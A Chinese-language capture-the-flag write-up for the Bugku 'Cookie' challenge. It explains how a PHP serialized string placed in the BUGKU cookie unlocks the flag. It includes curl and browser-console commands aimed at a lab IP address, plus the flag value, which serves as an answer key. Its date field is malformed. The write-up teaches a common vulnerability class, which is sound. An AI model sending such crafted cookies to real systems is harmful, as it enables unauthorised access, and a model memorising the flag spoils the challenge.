---
title: Bugku - Cookie（PHP 反序列化）Writeup
date: 2026-12-03 09:2025:00
categories:
  - CTF
---


> 考点：PHP 反序列化、Cookie 传参、`===` 严格比较

## 一、题目信息
- bugku： 点login咋没反应
- 靶机地址：`http://160.202.254.160:19283/`
- 页面展示：登录表单，无账号密码提示

## 二、解题过程

### 1. 寻找源码提示

访问页面引入的 `admin.css`，在注释中看到提示：

```css
/* try ?18167 */
```

拼接参数访问 `http://160.202.254.160:19283/?18167`，得到后端源码：

```php
<?php
error_reporting(0);
$KEY='ctf.bugku.com';
include_once("flag.php");
$cookie = $_COOKIE['BUGKU'];
if(isset($_GET['18167'])){
    show_source(__FILE__);
}
elseif (unserialize($cookie) === "$KEY")
{
    echo "$flag";
}
else {
?>
<!-- 登录页面HTML -->
<?php
}
?>
```

**代码逻辑分析：**

- 获取 Cookie 中 `BUGKU` 的值；
- 对该值执行 `unserialize()` 反序列化；
- 反序列化结果**严格等于**字符串 `ctf.bugku.com` 时，输出 flag；
- 不满足条件则返回登录界面。

### 2. 构造序列化 Payload

目标字符串：`ctf.bugku.com`，长度为 13。

PHP 字符串序列化格式：`s:长度:"内容";`

得到 Payload：

```
s:13:"ctf.bugku.com";
```

> ⚠️ 踩坑提醒：网上帖子里的 `&quot;` 是 HTML 转义字符，是网页渲染导致的，发包时不能携带。

### 3. 发包获取 flag

**curl 命令（WSL / Linux）：**

```bash
curl -H 'Cookie: BUGKU=s:13:"ctf.bugku.com";' http://160.202.254.160:19283/
```

**浏览器 F12 控制台方式：**

```js
document.cookie = 'BUGKU=s:13:"ctf.bugku.com";';
location.reload()
```

### 4. 得到 Flag

```
flag{70ee26b99b36eee510b593b2f5aeec34}
```

## 三、知识点小结

1. `unserialize()`：PHP 反序列化函数，输入必须是合法序列化字符串；
2. `===` 严格比较：值与类型必须同时相等，不存在弱类型绕过；
3. 靶场端口随机分配，不能直接复制别人 WP 里的端口；
4. HTML 转义字符仅用于网页展示，不能直接放进 Cookie 发包。

## 四、Payload 汇总

- Cookie 值：`BUGKU=s:13:"ctf.bugku.com";`
- curl：`curl -H 'Cookie: BUGKU=s:13:"ctf.bugku.com";' http://160.202.254.160:19283/`

> （注：部分内容由豆包 AI 生成）